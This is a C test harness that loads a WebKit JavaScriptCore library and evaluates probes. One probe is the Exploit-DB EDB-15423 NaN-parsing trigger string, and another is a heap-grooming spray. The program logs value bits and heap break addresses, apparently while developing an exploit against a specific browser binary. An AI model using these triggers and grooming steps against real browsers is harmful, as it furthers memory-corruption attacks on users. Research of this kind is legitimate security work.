#include <dlfcn.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <unistd.h>

typedef const struct OpaqueJSContext *JSContextRef;
typedef struct OpaqueJSContext *JSGlobalContextRef;
typedef const struct OpaqueJSValue *JSValueRef;
typedef struct OpaqueJSString *JSStringRef;
typedef struct OpaqueJSObject *JSObjectRef;
typedef struct OpaqueJSClass *JSClassRef;

typedef JSGlobalContextRef (*CreateContextFn)(JSClassRef);
typedef void (*ReleaseContextFn)(JSGlobalContextRef);
typedef JSStringRef (*CreateStringFn)(const char *);
typedef void (*ReleaseStringFn)(JSStringRef);
typedef JSValueRef (*EvaluateFn)(JSContextRef, JSStringRef, JSObjectRef,
                                 JSStringRef, int, JSValueRef *);
typedef double (*ToNumberFn)(JSContextRef, JSValueRef, JSValueRef *);
typedef JSStringRef (*ToStringFn)(JSContextRef, JSValueRef, JSValueRef *);
typedef size_t (*GetUtf8Fn)(JSStringRef, char *, size_t);

/* Match lb4wk's 0x25a828 BSS end so the emulated brk starts nearby. */
char browser_bss_pad[0x2487dc] __attribute__((aligned(1)));

#define LOAD_FN(handle, function, symbol)                                     \
    do {                                                                       \
        *(void **)(&function) = dlsym(handle, symbol);                         \
        if (!(function)) {                                                     \
            fprintf(stderr, "missing %s: %s\n", symbol, dlerror());           \
            return 3;                                                          \
        }                                                                      \
    } while (0)

static int probe(const char *label, const char *expression,
                 JSGlobalContextRef context, CreateStringFn create_string,
                 ReleaseStringFn release_string, EvaluateFn evaluate,
                 ToNumberFn to_number, ToStringFn to_string,
                 GetUtf8Fn get_utf8)
{
    JSStringRef script = create_string(expression);
    JSValueRef exception = NULL;
    JSValueRef value = evaluate(context, script, NULL, NULL, 1, &exception);
    release_string(script);
    if (exception) {
        fprintf(stderr, "%s: JavaScript evaluation raised an exception\n", label);
        return 1;
    }

    double number = to_number(context, value, &exception);
    if (exception) {
        fprintf(stderr, "%s: JSValueToNumber raised an exception\n", label);
        return 1;
    }

    uint64_t bits;
    memcpy(&bits, &number, sizeof(bits));
    JSStringRef text = to_string(context, value, NULL);
    char rendered[128] = {0};
    if (text) {
        get_utf8(text, rendered, sizeof(rendered));
        release_string(text);
    }
    printf("%s bits=0x%016llx string=%s\n", label,
           (unsigned long long)bits, rendered);
    return 0;
}

int main(void)
{
    printf("brk before JS=%p\n", sbrk(0));
    void *handle = dlopen("libwebkit-1.0.so.2", RTLD_LAZY | RTLD_LOCAL);
    if (!handle) {
        fprintf(stderr, "dlopen: %s\n", dlerror());
        return 2;
    }

    CreateContextFn create_context;
    ReleaseContextFn release_context;
    CreateStringFn create_string;
    ReleaseStringFn release_string;
    EvaluateFn evaluate;
    ToNumberFn to_number;
    ToStringFn to_string;
    GetUtf8Fn get_utf8;
    LOAD_FN(handle, create_context, "JSGlobalContextCreate");
    LOAD_FN(handle, release_context, "JSGlobalContextRelease");
    LOAD_FN(handle, create_string, "JSStringCreateWithUTF8CString");
    LOAD_FN(handle, release_string, "JSStringRelease");
    LOAD_FN(handle, evaluate, "JSEvaluateScript");
    LOAD_FN(handle, to_number, "JSValueToNumber");
    LOAD_FN(handle, to_string, "JSValueToStringCopy");
    LOAD_FN(handle, get_utf8, "JSStringGetUTF8CString");

    JSGlobalContextRef context = create_context(NULL);
    if (!context) {
        fputs("JSGlobalContextCreate returned NULL\n", stderr);
        return 4;
    }
    printf("brk after JS=%p\n", sbrk(0));

    int result = 0;
    result |= probe("canonical", "parseFloat('NaN')", context,
                    create_string, release_string, evaluate, to_number,
                    to_string, get_utf8);
    result |= probe("EDB-15423 positive",
                    "parseFloat('NAN(ffffe00572c60)')", context,
                    create_string, release_string, evaluate, to_number,
                    to_string, get_utf8);
    result |= probe("EDB-15423 negative",
                    "-parseFloat('NAN(ffffe00572c60)')", context,
                    create_string, release_string, evaluate, to_number,
                    to_string, get_utf8);
    result |= probe("heap-groomed negative",
                    "(function(){var s='A';do{s+=s;}while(s.length<0x1000);"
                    "var target=[];for(var i=0;i<1000;i++)target[i]=s;"
                    "return -parseFloat('NAN(ffffe00572c60)');})()",
                    context, create_string, release_string, evaluate,
                    to_number, to_string, get_utf8);
    printf("brk after heap spray=%p\n", sbrk(0));

    release_context(context);
    dlclose(handle);
    return result;
}
